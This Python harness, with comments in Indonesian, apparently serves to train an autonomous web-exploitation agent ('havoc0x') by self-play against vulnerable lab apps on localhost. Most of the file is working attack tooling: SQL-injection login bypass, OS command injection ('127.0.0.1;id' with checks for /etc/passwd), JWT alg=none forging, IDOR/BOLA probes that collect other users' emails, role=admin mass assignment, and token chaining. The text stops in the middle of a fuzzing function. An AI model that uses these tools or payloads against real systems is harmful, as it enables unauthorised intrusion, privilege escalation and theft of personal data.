# -*- coding: utf-8 -*-
"""
Agentic self-play versi vLLM — MAKSIMALKAN GPU B200 (target 80-95%).
Beda dari agentic_selfplay.py: generate lewat vLLM OpenAI-compatible API (bukan
model.generate lokal), dan jalanin BANYAK episode PARALEL (ThreadPoolExecutor).
vLLM continuous-batching -> puluhan request sekaligus -> GPU penuh.

Prasyarat: vLLM server jalan:
  ~/llama-ft-env/bin/python -m vllm.entrypoints.openai.api_server \
     --model /home/ubuntu/llama_ft/merged --dtype bfloat16 \
     --gpu-memory-utilization 0.90 --max-model-len 4096 --port 8000

Jalan:
  ~/llama-ft-env/bin/python -I ~/agentic_selfplay_vllm.py \
     --out ~/transcripts_full.jsonl --episodes 300 --concurrency 32
"""
import argparse, json, re, threading, os
_SMOKE_TEMP = float(os.environ.get("SMOKE_TEMP", "0.7"))
from concurrent.futures import ThreadPoolExecutor, as_completed
import requests

VLLM_URL = "http://127.0.0.1:8000/v1/chat/completions"
MODEL_NAME = "havoc0x"
UA = "Mozilla/5.0 (SecurityResearch; authorized-lab-test)"
MAX_STEPS = 16
TIMEOUT = 15

# Target KAYA-BUG (dibobot banyak biar flag-true naik). DVWA = bug beragam & reliable
# (sqli/xss/cmd-inj), juice-shop = auth-bypass + mass-assignment, VAmPI = chaining (JWT->IDOR/BOLA)
# + info-leak. Endpoint mati dibuang.
DVWA = "http://localhost:8080"
VAMPI = "http://localhost:5000"
XVWA = "http://localhost:8086"
DVGA = "http://localhost:8085"
BWAPP = "http://localhost:8083"
MUTILLIDAE = "http://localhost:8084"
TARGETS = [
    # --- DVWA (butuh cookie session low; harness auto-login) ---
    DVWA + "/vulnerabilities/sqli/?id=1&Submit=Submit",      # SQLi (error-sig + union)
    DVWA + "/vulnerabilities/sqli_blind/?id=1&Submit=Submit",# SQLi blind (time-based)
    DVWA + "/vulnerabilities/xss_r/?name=hello",             # reflected XSS
    DVWA + "/vulnerabilities/xss_s/",                         # stored XSS (form)
    DVWA + "/vulnerabilities/exec/",                          # command injection (form ip=)
    # --- Juice Shop (auth-bypass + mass-assignment reliable) ---
    "http://localhost:3000/rest/user/login",                 # SQLi auth-bypass (test_login)
    "http://localhost:3000/api/Users",                        # mass-assignment register (role=admin)
    # --- VAmPI (CHAINING + info-leak + DISCOVERY) ---
    VAMPI + "/",                                               # DISCOVERY: root only, model map sendiri
    VAMPI + "/users/v1/login",                                # chain start: login -> JWT
    VAMPI + "/users/v1/_debug",                               # info-leak: semua password plaintext
    VAMPI + "/users/v1/name1",                                # BOLA target (chain via http+token)
    VAMPI + "/users/v1/name2",                                # BOLA target lain (variasi chain)
    VAMPI + "/books/v1",                                       # DISCOVERY+chain: objek lain
    # --- sedikit endpoint "aman" biar model latihan juga conclude not_confirmed jujur ---
    "http://localhost:3000/api/Products/1",
    "http://localhost:3000/api/Feedbacks",
    # --- XVWA (lab baru: SQLi/XSS confirmed GET + kelas baru SSTI/SSRF/CMDi/IDOR via POST) ---
    XVWA + "/xvwa/vulnerabilities/sqli/?item=1",          # SQLi (sqli_dump confirmed, GET)
    XVWA + "/xvwa/vulnerabilities/reflected_xss/?item=x", # reflected XSS (xss_unescaped confirmed, GET)
    XVWA + "/xvwa/vulnerabilities/sqli_blind/?item=1",    # SQLi blind (time-based)
    XVWA + "/xvwa/vulnerabilities/cmdi/",                 # command injection (POST target=)
    XVWA + "/xvwa/vulnerabilities/idor/",                 # IDOR (POST item=)
    XVWA + "/xvwa/vulnerabilities/redirect/",            # open redirect
    # --- DVGA (lab baru: GraphQL introspection/injection — KELAS BARU) ---
    DVGA + "/graphql",                                    # GraphQL: discovery via introspection (tool_http POST)
    # --- bWAPP (lab baru: SQLi/XSS confirmed; login bee/bug auto) ---
    BWAPP + "/sqli_1.php?title=x&action=search",          # SQLi (sql_error + sqli_dump)
    BWAPP + "/xss_get.php?firstname=x&lastname=y&form=submit",  # reflected XSS
    # --- Mutillidae (lab baru: SQLi confirmed) ---
    MUTILLIDAE + "/index.php?page=user-info.php&username=x&password=y&user-info-php-submit-button=View",  # SQLi username
    # --- crAPI (lab baru: API BOLA/mass-assign via discovery+chain) ---
    "http://localhost:8888/identity/api/auth/signup",     # DISCOVERY: API register (model chain via http)
    "http://localhost:8888/workshop/api/shop/orders/1",   # BOLA: object ID lain bocorin PII (confirmed)
]
# bobot: ENDPOINT RELIABLE-KELUAR-FLAG diutamakan (putaran 13: naikin flag-true via ketersediaan bug).
# probe_reliability13 kebukti 15/16 vektor keluar flag -> bobot tinggi ke yg gampang, rendah ke yg susah (SSTI/SSRF/GraphQL/VAmPI-discovery) tapi jangan nol (variasi).
TARGET_WEIGHTS = {
    DVWA + "/vulnerabilities/sqli/?id=1&Submit=Submit": 4,
    DVWA + "/vulnerabilities/sqli_blind/?id=1&Submit=Submit": 2,
    DVWA + "/vulnerabilities/xss_r/?name=hello": 4,
    DVWA + "/vulnerabilities/xss_s/": 2,
    DVWA + "/vulnerabilities/exec/": 4,
    "http://localhost:3000/rest/user/login": 3,
    "http://localhost:3000/api/Users": 3,
    VAMPI + "/": 1,                 # discovery (susah -> turun)
    VAMPI + "/users/v1/login": 2,   # chaining
    VAMPI + "/users/v1/_debug": 2,  # info-leak (reliable)
    VAMPI + "/users/v1/name1": 4,   # BOLA chain (PUT /password reliable -> dibobot tinggi lagi)
    VAMPI + "/users/v1/name2": 4,   # BOLA chain (PUT /password reliable)
    VAMPI + "/books/v1": 1,         # discovery+chain
    "http://localhost:3000/api/Products/1": 1,
    "http://localhost:3000/api/Feedbacks": 1,
    # XVWA: SQLi/XSS/cmdi RELIABLE -> bobot tinggi; SSTI/SSRF susah -> rendah
    XVWA + "/xvwa/vulnerabilities/sqli/?item=1": 4,
    XVWA + "/xvwa/vulnerabilities/reflected_xss/?item=x": 4,
    XVWA + "/xvwa/vulnerabilities/sqli_blind/?item=1": 2,
    XVWA + "/xvwa/vulnerabilities/cmdi/": 3,
    XVWA + "/xvwa/vulnerabilities/idor/": 2,
    XVWA + "/xvwa/vulnerabilities/redirect/": 1,
    DVGA + "/graphql": 3,                          # GraphQL introspection RELIABLE (test_graphql) -> info_leak
    # bWAPP/Mutillidae: SQLi/XSS RELIABLE -> bobot tinggi
    BWAPP + "/sqli_1.php?title=x&action=search": 3,
    BWAPP + "/xss_get.php?firstname=x&lastname=y&form=submit": 3,
    MUTILLIDAE + "/index.php?page=user-info.php&username=x&password=y&user-info-php-submit-button=View": 3,
    "http://localhost:8888/identity/api/auth/signup": 1,   # crAPI discovery+chain (susah)
    "http://localhost:8888/workshop/api/shop/orders/1": 2,  # crAPI BOLA
}
WEIGHTED_TARGETS = []
for _t in TARGETS:
    WEIGHTED_TARGETS.extend([_t] * TARGET_WEIGHTS.get(_t, 1))

import threading as _thr
_TOK = _thr.local()  # token terakhir per-episode (buat $TOKEN placeholder)
SESSION = requests.Session()
SESSION.headers.update({"User-Agent": UA})
# Target online (lab testing) sering sertifikat SSL bermasalah (expired/self-signed/badssl) ->
# verify=False biar tool nggak gagal konek. Aman: ini lab authorized, bukan transaksi sensitif.
SESSION.verify = False
try:
    requests.packages.urllib3.disable_warnings()
except Exception:
    pass

_VAMPI_READY = [False]
def _vampi_init():
    """VAmPI butuh /createdb sekali buat populate user. Idempotent."""
    if _VAMPI_READY[0]:
        return
    try:
        SESSION.get(VAMPI + "/createdb", timeout=TIMEOUT)
        _VAMPI_READY[0] = True
    except Exception:
        pass

_DVWA_READY = [False]
def _dvwa_login():
    """Login DVWA admin/password + set security=low, taruh cookie di SESSION global.
    Dipanggil sekali di awal; semua request DVWA otomatis bawa PHPSESSID + security=low."""
    import threading as _th
    if _DVWA_READY[0]:
        return
    with _th.Lock():
        if _DVWA_READY[0]:
            return
        try:
            def _tok(path):
                rr = SESSION.get(DVWA + path, timeout=TIMEOUT)
                mm = re.search(r"name=['\"]user_token['\"]\s+value=['\"]([0-9a-f]+)['\"]", rr.text)
                return mm.group(1) if mm else ""
            SESSION.post(DVWA + "/setup.php", data={"create_db": "Create / Reset Database", "user_token": _tok("/setup.php")}, timeout=30)
            SESSION.post(DVWA + "/login.php", data={"username": "admin", "password": "password", "Login": "Login", "user_token": _tok("/login.php")}, timeout=TIMEOUT)
            SESSION.post(DVWA + "/security.php", data={"security": "low", "seclev_submit": "Submit", "user_token": _tok("/security.php")}, timeout=TIMEOUT)
            # security=low juga via cookie (beberapa halaman baca cookie)
            SESSION.cookies.set("security", "low")
            _DVWA_READY[0] = True
        except Exception:
            pass

XVWA = "http://localhost:8086"
_XVWA_READY = [False]
def _xvwa_init():
    """XVWA butuh setup DB sekali + login admin/admin. Idempotent."""
    import threading as _th
    if _XVWA_READY[0]:
        return
    with _th.Lock():
        if _XVWA_READY[0]:
            return
        try:
            SESSION.get(XVWA + "/xvwa/setup/?submit=yes", timeout=30)
            SESSION.post(XVWA + "/xvwa/setup/", data={"submit": "1"}, timeout=30)
            SESSION.post(XVWA + "/xvwa/login.php", data={"username": "admin", "password": "admin"}, timeout=TIMEOUT)
            _XVWA_READY[0] = True
        except Exception:
            pass

BWAPP = "http://localhost:8083"
_BWAPP_READY = [False]
def _bwapp_init():
    """bWAPP butuh install DB sekali + login bee/bug + security low. Idempotent."""
    import threading as _th
    if _BWAPP_READY[0]:
        return
    with _th.Lock():
        if _BWAPP_READY[0]:
            return
        try:
            SESSION.get(BWAPP + "/install.php?install=yes", timeout=30)
            SESSION.get(BWAPP + "/login.php", timeout=TIMEOUT)
            SESSION.post(BWAPP + "/login.php", data={"login": "bee", "password": "bug", "security_level": "0", "form": "submit"}, timeout=TIMEOUT)
            _BWAPP_READY[0] = True
        except Exception:
            pass

MUTILLIDAE = "http://localhost:8084"
_MUT_READY = [False]
def _mutillidae_init():
    """Mutillidae butuh setup DB sekali (idempotent). Nggak perlu login buat vuln dasar."""
    import threading as _th2
    if _MUT_READY[0]:
        return
    with _th2.Lock():
        if _MUT_READY[0]:
            return
        try:
            SESSION.get(MUTILLIDAE + "/set-up-database.php", timeout=30)
            _MUT_READY[0] = True
        except Exception:
            pass

def fix_url(u):
    if not isinstance(u, str): return u
    u = u.strip()
    u = re.sub(r"^(https?):\s+", r"\1://", u)       # "http: //x" -> "http://x"
    u = re.sub(r"^(https?):/([^/])", r"\1://\2", u) # "http:/x" -> "http://x"
    u = re.sub(r"^(https?):([^/])", r"\1://\2", u)  # "http:localhost" -> "http://localhost"
    # "/localhost:5000/..." atau "//localhost:5000/..." (skema hilang) -> tambah http://
    m = re.match(r"^/{1,2}(localhost|127\.0\.0\.1)(:\d+)?(/.*)?$", u)
    if m:
        u = "http://" + m.group(1) + (m.group(2) or "") + (m.group(3) or "")
    # "localhost:5000/..." tanpa skema sama sekali
    if re.match(r"^(localhost|127\.0\.0\.1)(:\d+)?/", u):
        u = "http://" + u
    return u

def _get(url, **kw):
    kw.setdefault("timeout", TIMEOUT)
    kw.setdefault("allow_redirects", kw.pop("follow", True))
    if isinstance(url, str) and ":8086" in url:
        _xvwa_init()
    elif isinstance(url, str) and ":8083" in url:
        _bwapp_init()
    elif isinstance(url, str) and ":8084" in url:
        _mutillidae_init()
    elif isinstance(url, str) and (":8080" in url or "/vulnerabilities/" in url):
        _dvwa_login()
    if isinstance(url, str) and ":5000" in url:
        _vampi_init()
    return SESSION.get(url, **kw)

def tool_get_headers(args):
    url = fix_url(args.get("url"))
    try:
        r = _get(url, follow=True)
        return "\n".join(["HTTP %d" % r.status_code] + ["%s: %s" % (k, v) for k, v in r.headers.items()][:40])
    except Exception as e:
        return "ERROR: %s" % e

def tool_get_body_summary(args):
    url = fix_url(args.get("url"))
    try:
        r = _get(url, follow=True); b = r.text
        title = re.search(r"<title[^>]*>(.*?)</title>", b, re.I | re.S)
        forms = re.findall(r"<form[^>]*>", b, re.I)
        inputs = re.findall(r'<input[^>]*name=["\']([^"\']+)["\']', b, re.I)
        links = sorted(set(re.findall(r'href=["\'](/[^"\'>\s]+)', b, re.I)))[:20]
        params = sorted(set(re.findall(r'[?&]([a-zA-Z0-9_]+)=', b)))[:20]
        return json.dumps({"status": r.status_code, "title": (title.group(1).strip()[:80] if title else None),
                           "forms": [f[:160] for f in forms[:4]], "input_names": inputs[:20],
                           "internal_links": links, "query_params_seen": params, "body_len": len(b)})
    except Exception as e:
        return "ERROR: %s" % e

def tool_probe_path(args):
    base = fix_url(args.get("base") or args.get("url") or "")
    path = args.get("path", "/")
    m = re.match(r"(https?://[^/]+)", base or ""); origin = m.group(1) if m else base
    p = path if path.startswith("/") else "/" + path
    try:
        r = _get(origin + p, follow=False)
        return "%s -> HTTP %d%s" % (p, r.status_code, (" Location: " + r.headers.get("Location", "")) if r.is_redirect else "")
    except Exception as e:
        return "ERROR: %s" % e

def _html_escaped(s):
    # bentuk ter-encode dari payload (kalau server nge-escape, refleksi jadi ini -> AMAN, bukan XSS)
    return (s.replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;")
             .replace('"', "&quot;").replace("'", "&#x27;").replace("'", "&#39;"))

def tool_test_param(args):
    url = fix_url(args.get("url")); param = args.get("param"); payload = args.get("payload", "")
    if not url or not param: return "ERROR: need url and param"
    sep = "&" if "?" in url else "?"
    if re.search(r"[?&]%s=" % re.escape(param), url):
        test_url = re.sub(r"([?&]%s=)[^&]*" % re.escape(param), r"\g<1>" + requests.utils.quote(payload), url)
    else:
        test_url = url + sep + param + "=" + requests.utils.quote(payload)
    try:
        import time as _t
        t0 = _t.time(); r = _get(test_url, follow=False); elapsed = round(_t.time() - t0, 2)
        body = r.text
        reflected = bool(payload) and payload in body
        esc = _html_escaped(payload)
        reflected_escaped = bool(payload) and esc != payload and esc in body
        # XSS TERBUKTI: payload butuh angle-bracket (< atau >) yg mantul UNESCAPED di konteks HTML.
        # Quote-only reflection di JSON/error API BUKAN XSS (FP crAPI: ' muncul di "Method 'GET'...").
        ctype = (r.headers.get("Content-Type") or "").lower()
        is_html_ctx = ("html" in ctype) or (not ctype)  # kalau header absen, cek via marker HTML di body
        if not is_html_ctx:
            is_html_ctx = bool(re.search(r"<html|<body|<!doctype", body, re.I))
        has_angle = ("<" in payload) or (">" in payload)
        xss_unescaped = bool(reflected and has_angle and is_html_ctx and not (reflected_escaped and not reflected))
        # SQLi: signature error SQL eksplisit ATAU anomali timing (blind sleep-based)
        sql_err = bool(re.search(r"SQL syntax|mysql_fetch|ORA-\d+|SQLite|PostgreSQL.*ERROR|Unclosed quotation|Warning.*mysqli|SQLSTATE|SqlException|syntax error at or near|quoted string not properly terminated", body, re.I))
        sql_time_blind = bool(re.search(r"sleep\s*\(\s*\d|pg_sleep|waitfor\s+delay|benchmark\s*\(", payload, re.I) and elapsed >= 4.0)
        # SQLi DUMP (UNION/boolean sukses): payload berisi OR/UNION + response bocorin banyak baris data
        # (DVWA: "First name:" / "Surname:" berulang; atau >1 record muncul dari injeksi tautologi)
        is_sqli_payload = bool(re.search(r"'\s*or\s*'?1'?\s*=\s*'?1|union\s+select|or\s+1=1", payload, re.I))
        dump_markers = len(re.findall(r"First name:|Surname:|admin|password", body, re.I))
        sqli_dump = bool(is_sqli_payload and dump_markers >= 4 and r.status_code == 200)
        # Open-redirect: Location header ngarah ke HOST LUAR yang disebut di payload
        loc = r.headers.get("Location", "") if (r.is_redirect or r.status_code in (301,302,303,307,308)) else ""
        open_redirect = False
        if loc:
            m = re.search(r"https?://([^/]+)", payload) or re.search(r"//([^/]+)", payload)
            ext_host = m.group(1).lower() if m else None
            lm = re.search(r"^https?://([^/]+)|^//([^/]+)", loc)
            loc_host = (lm.group(1) or lm.group(2)).lower() if lm else None
            tm = re.search(r"https?://([^/]+)", url)
            orig_host = tm.group(1).lower() if tm else None
            open_redirect = bool(loc_host and loc_host != orig_host and (not ext_host or ext_host == loc_host))
        snippet = (body[max(0, body.find(payload) - 40): body.find(payload) + len(payload) + 40] if reflected else None)
        return json.dumps({"test_url": test_url[:200], "status": r.status_code, "elapsed_sec": elapsed,
                           "payload_reflected_raw": reflected, "payload_reflected_escaped_only": bool(reflected_escaped and not reflected),
                           "xss_unescaped_confirmed": xss_unescaped,
                           "sql_error_signature": sql_err, "sql_time_blind_confirmed": sql_time_blind,
                           "sqli_dump_confirmed": sqli_dump,
                           "redirect_location": loc or None, "open_redirect_confirmed": open_redirect,
                           "body_len": len(body), "snippet_around_payload": snippet})
    except Exception as e:
        return "ERROR: %s" % e

def _jwt_decode(tok):
    """Decode JWT header+payload (tanpa verify) -> (header, payload, sig) atau None."""
    import base64
    parts = tok.split(".")
    if len(parts) != 3:
        return None
    def b64(s):
        s += "=" * (-len(s) % 4)
        try: return json.loads(base64.urlsafe_b64decode(s).decode("utf-8", "ignore"))
        except Exception: return None
    return b64(parts[0]), b64(parts[1]), parts[2]

def tool_test_login(args):
    """Auth bypass: POST kredensial (SQLi/bypass) ke endpoint login, deteksi login sukses.
    args: url, email/user param, payload (mis. ' OR 1=1--), password opsional."""
    url = fix_url(args.get("url"))
    email = args.get("email") or args.get("user") or args.get("payload") or "' OR 1=1--"
    pw = args.get("password", "x")
    efield = args.get("email_field", "email"); pfield = args.get("password_field", "password")
    if not url: return "ERROR: need url"
    try:
        body = {efield: email, pfield: pw}
        r = SESSION.post(url, json=body, timeout=TIMEOUT, allow_redirects=False)
        txt = r.text[:1500]
        # tanda login sukses: token/authentication di response, atau set-cookie sesi
        tok_m = re.search(r'"(?:token|authentication|access_token)"\s*:\s*"([^"]{20,})"', txt)
        got_token = bool(tok_m) or bool(re.search(r'\btoken\b.*[A-Za-z0-9_\-]{20,}\.', txt))
        set_cookie = r.headers.get("Set-Cookie", "")
        session_cookie = bool(re.search(r"(session|token|jwt|auth)", set_cookie, re.I))
        # bypass terbukti kalau payload injeksi + dapat token (status 200) tanpa kredensial valid
        auth_bypass = bool((got_token or session_cookie) and r.status_code in (200, 201, 302) and
                           any(s in str(email) for s in ["'", "--", " OR ", "||", "1=1"]))
        out = {"login_url": url, "status": r.status_code, "payload_email": str(email)[:60],
               "got_token": got_token, "set_session_cookie": session_cookie,
               "auth_bypass_confirmed": auth_bypass,
               "token_sample": (tok_m.group(1)[:60] + "...") if tok_m else None,
               "resp_snippet": txt[:160]}
        return json.dumps(out)
    except Exception as e:
        return "ERROR: %s" % e

def tool_test_cookie_jwt(args):
    """Analisa token/cookie: JWT alg=none / lemah / klaim role/saldo bisa dimanipulasi.
    args: token (string JWT) ATAU url (buat ambil Set-Cookie/token dari login response)."""
    tok = args.get("token")
    try:
        if not tok and args.get("url"):
            url = fix_url(args.get("url"))
            r = SESSION.post(url, json={"email": args.get("email", "' OR 1=1--"), "password": "x"},
                             timeout=TIMEOUT, allow_redirects=False)
            m = re.search(r'"(?:token|authentication|access_token)"\s*:\s*"([^"]{20,})"', r.text)
            if m: tok = m.group(1)
            else:
                ck = r.headers.get("Set-Cookie", "")
                mm = re.search(r"(?:token|jwt|session)=([^;]+)", ck, re.I)
                tok = mm.group(1) if mm else None
        if not tok:
            return json.dumps({"error": "no token found", "jwt_weak_confirmed": False})
        dec = _jwt_decode(tok)
        if not dec:
            return json.dumps({"is_jwt": False, "token_sample": tok[:60], "jwt_weak_confirmed": False})
        header, payload, sig = dec
        alg = (header or {}).get("alg", "")
        alg_none = str(alg).lower() in ("none", "")
        # klaim sensitif yang bisa dimanipulasi (role/admin/saldo/email)
        sensitive = {}
        p = payload or {}
        for k in list(p.keys()):
            if re.search(r"role|admin|is_?admin|balance|saldo|wallet|amount|email|user", str(k), re.I):
                sensitive[k] = p[k]
        # JWT lemah: alg none (bisa forging bebas) ATAU klaim role/saldo ada di payload (editable kalau sig lemah)
        jwt_weak = bool(alg_none)
        out = {"is_jwt": True, "alg": alg, "alg_none": alg_none,
               "sensitive_claims": sensitive, "has_role_or_balance_claim": bool(sensitive),
               "jwt_weak_confirmed": jwt_weak, "sig_len": len(sig),
               "note": "alg=none -> token bisa di-forge tanpa secret (fatal)" if alg_none else
                       ("payload punya klaim role/saldo -> target manipulasi" if sensitive else "no obvious weakness")}
        return json.dumps(out)
    except Exception as e:
        return "ERROR: %s" % e

def tool_test_idor(args):
    """IDOR/broken access: akses resource milik ID lain tanpa otorisasi.
    args: url_template (pakai {id}) atau url+id_values (list), opsional cookie/token header.
    Terbukti kalau >=2 id beda balas 200 dengan data berbeda (bisa baca punya orang lain)."""
    url = fix_url(args.get("url"))
    if not url: return "ERROR: need url"
    ids = args.get("id_values") or args.get("ids") or [1, 2, 3]
    if isinstance(ids, str):
        ids = [x.strip() for x in ids.split(",") if x.strip()]
    tok = args.get("token")
    if tok and ("$TOKEN" in str(tok) or str(tok) in ("<JWT>","<token>","<TOKEN>")) and getattr(_TOK,"last",None):
        tok = _TOK.last
    headers = {"Authorization": "Bearer %s" % tok} if tok else {}
    base = re.sub(r"/\d+(?=/?$|\?)", "/{id}", url) if "{id}" not in url else url
    try:
        seen = []; bodies = {}
        for i in ids[:5]:
            u = base.replace("{id}", str(i)) if "{id}" in base else (url.rstrip("/") + "/" + str(i))
            r = SESSION.get(u, headers=headers, timeout=TIMEOUT, allow_redirects=False)
            seen.append((str(i), r.status_code, len(r.text)))
            bodies[str(i)] = r.text[:400]
        ok = [(i, st, ln) for (i, st, ln) in seen if st == 200 and ln > 20]
        distinct_bodies = len(set(bodies[i] for i, st, ln in ok)) if ok else 0
        idor = bool(len(ok) >= 2 and distinct_bodies >= 2 and not tok)  # tanpa auth tapi bisa baca banyak objek beda
        # BOLA (broken object auth): PAKAI token sendiri TAPI objek ID lain bocorin PII (email/phone) user lain.
        # crAPI style: /orders/{id} balas 200 + email/number orang lain walau token kita.
        all_bodies = " ".join(bodies.values())
        pii_hits = len(set(re.findall(r"[a-z0-9._%+-]+@[a-z0-9.-]+\.[a-z]{2,}", all_bodies, re.I)))
        bola = bool(tok and len(ok) >= 1 and pii_hits >= 1 and distinct_bodies >= 1)
        leaked = re.findall(r"[a-z0-9._%+-]+@[a-z0-9.-]+\.[a-z]{2,}", all_bodies, re.I)[:3]
        return json.dumps({"url_base": base, "tried": seen, "accessible_without_auth": len(ok),
                           "distinct_bodies": distinct_bodies, "idor_confirmed": idor,
                           "broken_object_auth_confirmed": bola, "leaked_pii_sample": leaked,
                           "note": ("BOLA: read other users' objects WITH token -> leaked PII" if bola
                                    else "multiple objects readable w/o auth -> IDOR/broken access" if idor
                                    else "no clear IDOR/BOLA")})
    except Exception as e:
        return "ERROR: %s" % e

def tool_test_mass_assignment(args):
    """Mass assignment / privilege-escalation: kirim field terlarang (role/isAdmin/saldo)
    saat register/update, cek apakah diterima (fatal: jadi admin / saldo naik).
    args: url, method(POST/PUT), base_fields(dict), evil_field, evil_value."""
    url = fix_url(args.get("url"))
    if not url: return "ERROR: need url"
    method = (args.get("method") or "POST").upper()
    base = args.get("base_fields") or {"email": "ma_%d@test.local" % (abs(hash(url)) % 99999), "password": "Passw0rd!1"}
    ef = args.get("evil_field") or "role"
    ev = args.get("evil_value", "admin")
    tok = args.get("token")
    if tok and ("$TOKEN" in str(tok) or str(tok) in ("<JWT>","<token>","<TOKEN>")) and getattr(_TOK,"last",None):
        tok = _TOK.last
    headers = {"Authorization": "Bearer %s" % tok} if tok else {}
    try:
        payload = dict(base); payload[ef] = ev
        fn = SESSION.post if method == "POST" else SESSION.put
        r = fn(url, json=payload, headers=headers, timeout=TIMEOUT, allow_redirects=False)
        txt = r.text[:800]
        # terbukti kalau response echo balik field terlarang dgn nilai kita (diterima server)
        accepted = bool(re.search(r'"%s"\s*:\s*"?%s"?' % (re.escape(ef), re.escape(str(ev))), txt, re.I))
        return json.dumps({"url": url, "status": r.status_code, "evil_field": ef, "evil_value": ev,
                           "field_accepted_in_response": accepted,
                           "mass_assignment_confirmed": bool(accepted and r.status_code in (200, 201)),
                           "resp_snippet": txt[:200]})
    except Exception as e:
        return "ERROR: %s" % e

def tool_test_cmd_inject(args):
    """Command injection: kirim payload shell (;id, |id, `id`, $(id)) ke param/form,
    cek output perintah OS (uid=.. gid=..) muncul di response -> RCE/command-inj FATAL.
    args: url, param (default 'ip'), payload (default '127.0.0.1;id'), method(GET/POST), extra(dict form lain)."""
    url = fix_url(args.get("url"))
    if not url:
        return "ERROR: need url"
    param = args.get("param", "ip")
    payload = args.get("payload", "127.0.0.1;id")
    method = (args.get("method") or "POST").upper()
    extra = args.get("extra") or {}
    try:
        # DVWA exec butuh user_token dari form -> ambil dulu
        tok = ""
        if "dvwa" in url.lower() or ":8080" in url or "/vulnerabilities/" in url:
            _dvwa_login()
            rr = SESSION.get(url, timeout=TIMEOUT)
            mm = re.search(r"name=['\"]user_token['\"]\s+value=['\"]([0-9a-f]+)['\"]", rr.text)
            tok = mm.group(1) if mm else ""
        data = {param: payload, "Submit": "Submit"}
        if tok:
            data["user_token"] = tok
        data.update(extra)
        if method == "GET":
            r = _get(url, params=data, follow=False)
        else:
            r = SESSION.post(url, data=data, timeout=TIMEOUT, allow_redirects=False)
        body = r.text
        # bukti RCE: output `id` (uid= gid=), `whoami`, atau isi /etc/passwd (root:x:)
        cmd_out = bool(re.search(r"uid=\d+\([^)]*\)\s+gid=\d+", body) or
                       re.search(r"root:.*:0:0:", body) or
                       re.search(r"\b(Linux|Darwin)\b.*\b\d+\.\d+", body))
        m = re.search(r"(uid=\d+\([^)]*\)\s+gid=\d+[^\n<]*)", body)
        proof = m.group(1)[:120] if m else None
        return json.dumps({"url": url, "param": param, "status": r.status_code, "payload": payload[:60],
                           "cmd_injection_confirmed": cmd_out, "proof": proof,
                           "note": "OS command output in response -> remote command execution (FATAL)" if cmd_out else "no command output"})
    except Exception as e:
        return "ERROR: %s" % e

def tool_http(args):
    """HTTP request generik buat CHAINING: GET/POST/PUT/DELETE dgn headers custom
    (termasuk Authorization: Bearer <token dari step sebelumnya>) + json/data body.
    Deteksi by-evidence:
    - broken_object_auth_confirmed: modif/hapus resource punya ORANG LAIN berhasil (2xx) pakai token user biasa
      (args sertakan 'victim' = identitas korban yang beda dari pelaku -> bukti akses lintas-objek).
    - info_leak_confirmed: response bocorin rahasia (password/secret/token/private key/hash) milik banyak user.
    args: url, method(GET/POST/PUT/DELETE), headers(dict), json(dict) atau data, victim(opsional str), actor(opsional str)."""
    url = fix_url(args.get("url"))
    if not url:
        return "ERROR: need url"
    _lt0 = getattr(_TOK, "last", None)
    if _lt0:
        for ph in ("$TOKEN","{{TOKEN}}","<TOKEN>"):
            if ph in str(url): url = str(url).replace(ph, _lt0)
    if ":5000" in url: _vampi_init()
    if ":8080" in url or "/vulnerabilities/" in url: _dvwa_login()
    method = (args.get("method") or "GET").upper()
    headers = args.get("headers") or {}
    if isinstance(headers, str):
        try: headers = json.loads(headers)
        except Exception: headers = {}
    # $TOKEN placeholder: model cukup tulis "Bearer $TOKEN" -> harness ganti token terakhir (copy-paste mekanis)
    _lt = getattr(_TOK, "last", None)
    def _sub(x):
        if isinstance(x, str):
            for ph in ("$TOKEN", "{{TOKEN}}", "{{token}}", "<TOKEN>", "<token>", "$token"):
                if _lt and ph in x: x = x.replace(ph, _lt)
            return x
        if isinstance(x, dict): return {k:_sub(v) for k,v in x.items()}
        if isinstance(x, list): return [_sub(v) for v in x]
        return x
    headers = _sub(headers)
    jbody = args.get("json"); dbody = args.get("data")
    if getattr(_TOK, "last", None):
        if isinstance(jbody, (dict, list, str)): jbody = _sub(jbody)
        if isinstance(dbody, (dict, list, str)): dbody = _sub(dbody)
    victim = args.get("victim"); actor = args.get("actor")
    try:
        fn = {"GET": SESSION.get, "POST": SESSION.post, "PUT": SESSION.put,
              "DELETE": SESSION.delete, "PATCH": SESSION.patch}.get(method, SESSION.get)
        kw = {"timeout": TIMEOUT, "allow_redirects": False, "headers": headers}
        if jbody is not None: kw["json"] = jbody
        elif dbody is not None: kw["data"] = dbody
        r = fn(url, **kw)
        body = r.text[:1500]
        # info leak: >=2 kredensial/secret berbeda bocor
        leak_hits = len(re.findall(r'"(?:password|passwd|secret|api[_-]?key|private[_-]?key|token|hash)"\s*:\s*"[^"]+"', body, re.I))
        plain_pw = len(re.findall(r'"password"\s*:\s*"[^"]+"', body, re.I))
        info_leak = bool(leak_hits >= 2 or plain_pw >= 2)
        # broken object auth: aksi tulis/hapus (PUT/DELETE/PATCH/POST) ke resource korban != pelaku, status 2xx
        is_write = method in ("PUT", "DELETE", "PATCH", "POST")
        cross_obj = bool(victim and actor and str(victim) != str(actor) and str(victim) in url)
        broken_obj = bool(is_write and cross_obj and 200 <= r.status_code < 300)
        # EKSTRAK token/JWT UTUH biar model copy dari sini (bukan snippet terpotong -> 400/401)
        tokm = re.search(r'"(?:auth_token|token|access_token|jwt)"\s*:\s*"([^"]+)"', body)
        extracted = tokm.group(1) if tokm else (re.search(r'(eyJ[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]+)', body).group(1) if re.search(r'eyJ[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]+', body) else None)
        out = {"url": url[:160], "method": method, "status": r.status_code,
               "used_authorization": bool(headers.get("Authorization") or headers.get("authorization")),
               "info_leak_confirmed": info_leak, "leaked_secret_count": leak_hits + plain_pw,
               "broken_object_auth_confirmed": broken_obj,
               "victim": victim, "actor": actor,
               "resp_snippet": body[:260]}
        if extracted:
            out["extracted_token"] = extracted
            _TOK.last = extracted  # simpan buat $TOKEN di call berikutnya
        return json.dumps(out)
    except Exception as e:
        return "ERROR: %s" % e

def tool_fuzz(args):
    """FUZZING anomali generatif: kirim beberapa payload ke param, bandingin response
    (status/body_len/timing) vs BASELINE (nilai normal). Flag anomaly_confirmed kalau ada
    payload yg bikin deviasi BESAR & reproducible (bukan sekali fluke) -> indikasi vektor baru.
    args: url, param, payloads(list) ATAU auto(bool untuk set bawaan), baseline(str nilai normal)."""
